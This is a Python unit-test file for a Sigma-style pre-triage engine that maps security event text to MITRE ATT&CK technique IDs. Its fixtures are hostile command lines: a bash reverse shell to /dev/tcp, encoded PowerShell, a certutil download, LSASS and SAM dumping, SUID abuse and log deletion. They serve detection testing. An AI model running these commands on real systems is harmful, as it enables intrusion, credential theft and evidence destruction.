"""Unit tests for the offline Sigma-style pre-triage engine."""

from __future__ import annotations

import re

import pytest

from ai.schemas.outputs import EventContext
from ai.sigma_pre_triage import (
    SIGMA_RULES,
    render_sigma_hints,
    run_sigma_pre_triage,
    validate_technique_id,
)

TECHNIQUE_RE = re.compile(r"^T\d{4}(\.\d{3})?$")


def event(description: str, event_id: str = "e1", **overrides: object) -> EventContext:
    payload: dict[str, object] = {
        "id": event_id,
        "occurred_at": "2026-12-02T14:01:10Z",
        "event_category": "process_execution",
        "rule_id": "92000",
        "rule_level": 10,
        "rule_description": description,
    }
    payload.update(overrides)
    return EventContext.model_validate(payload)


def test_every_rule_has_a_valid_technique_id() -> None:
    assert SIGMA_RULES
    for rule in SIGMA_RULES:
        assert TECHNIQUE_RE.fullmatch(rule.technique_id), rule.technique_id
        assert rule.severity in {"low", "medium", "high", "critical"}


def test_rule_ids_are_unique() -> None:
    ids = [rule.rule_id for rule in SIGMA_RULES]
    assert len(ids) == len(set(ids))


@pytest.mark.parametrize(
    "technique_id",
    [
        "T1059.001",
        "T1059.003",
        "T1003.001",
        "T1003.002",
        "T1110.001",
        "T1110",
        "T1543.003",
        "T1053.005",
        "T1548.003",
        "T1548.001",
        "T1070.001",
        "T1070.002",
        "T1059.004",
        "T1071.001",
        "T1218",
    ],
)
def test_required_techniques_are_covered(technique_id: str) -> None:
    assert technique_id in {rule.technique_id for rule in SIGMA_RULES}


@pytest.mark.parametrize("bad", ["", "T123", "T12345", "t1059.001", "T1059.01", "T1059.0001"])
def test_invalid_technique_ids_are_rejected(bad: str) -> None:
    with pytest.raises(ValueError):
        validate_technique_id(bad)


def test_encoded_powershell_maps_to_t1059_001() -> None:
    hints = run_sigma_pre_triage([event("powershell.exe -nop -w hidden -enc SQBFAFgA")])
    assert any(hint.technique_id == "T1059.001" for hint in hints)


def test_lolbin_maps_to_t1218() -> None:
    hints = run_sigma_pre_triage([event("certutil -urlcache -f http://x/y.exe y.exe")])
    assert any(hint.technique_id == "T1218" for hint in hints)


def test_lsass_and_sam_dumps_are_distinguished() -> None:
    lsass = run_sigma_pre_triage([event("procdump.exe -ma lsass.exe lsass.dmp")])
    assert any(hint.technique_id == "T1003.001" for hint in lsass)

    sam = run_sigma_pre_triage([event("reg save hklm\\sam C:\\temp\\sam.hiv")])
    assert any(hint.technique_id == "T1003.002" for hint in sam)


def test_brute_force_and_spray() -> None:
    brute = run_sigma_pre_triage([event("sshd: authentication failure for root")])
    assert any(hint.technique_id == "T1110.001" for hint in brute)

    spray = run_sigma_pre_triage([event("password spray detected across accounts")])
    assert any(hint.technique_id == "T1110" for hint in spray)


def test_service_and_scheduled_task_persistence() -> None:
    service = run_sigma_pre_triage([event("Event ID: 7045 service installed")])
    assert any(hint.technique_id == "T1543.003" for hint in service)

    task = run_sigma_pre_triage([event("schtasks /create /tn evil /tr cmd.exe")])
    assert any(hint.technique_id == "T1053.005" for hint in task)


def test_sudo_and_suid_escalation() -> None:
    sudo = run_sigma_pre_triage([event("sudo su - root")])
    assert any(hint.technique_id == "T1548.003" for hint in sudo)

    suid = run_sigma_pre_triage([event("chmod u+s /tmp/rootme")])
    assert any(hint.technique_id == "T1548.001" for hint in suid)


def test_log_clearing_windows_and_linux() -> None:
    windows = run_sigma_pre_triage([event("Event ID: 1102 audit log cleared")])
    assert any(hint.technique_id == "T1070.001" for hint in windows)

    linux = run_sigma_pre_triage([event("rm -rf /var/log/auth.log")])
    assert any(hint.technique_id == "T1070.002" for hint in linux)


def test_reverse_shell_and_c2() -> None:
    shell = run_sigma_pre_triage([event("bash -i >& /dev/tcp/8.8.8.8/4444 0>&1")])
    assert any(hint.technique_id == "T1059.004" for hint in shell)

    c2 = run_sigma_pre_triage([event("User-Agent: python-requests beacon interval 60")])
    assert any(hint.technique_id == "T1071.001" for hint in c2)


def test_benign_text_produces_no_hints() -> None:
    assert run_sigma_pre_triage([event("user logged in successfully from office")]) == ()


def test_hints_are_deterministic_and_carry_matched_fields() -> None:
    events = [
        event("sudo su - root", "e1", username="alice"),
        event("bash -i >& /dev/tcp/8.8.8.8/4444", "e2"),
    ]
    first = run_sigma_pre_triage(events)
    second = run_sigma_pre_triage(events)
    assert first == second
    rule_order = [rule.rule_id for rule in SIGMA_RULES]
    ids = [hint.rule_id for hint in first]
    assert ids == sorted(ids, key=rule_order.index)
    assert all(hint.matched_fields for hint in first)
    assert any("event[e1]" in field for hint in first for field in hint.matched_fields)


def test_render_is_stable_xml() -> None:
    hints = run_sigma_pre_triage([event("sudo su - root")])
    rendered = render_sigma_hints(hints)
    assert rendered == render_sigma_hints(hints)
    assert rendered.startswith('<sigma_pre_triage_hints count="')
    assert 'technique_id="T1548.003"' in rendered
    assert rendered.rstrip().endswith("</sigma_pre_triage_hints>")


def test_empty_hints_render_count_zero() -> None:
    assert render_sigma_hints(()) == ('<sigma_pre_triage_hints count="0">\n</sigma_pre_triage_hints>')
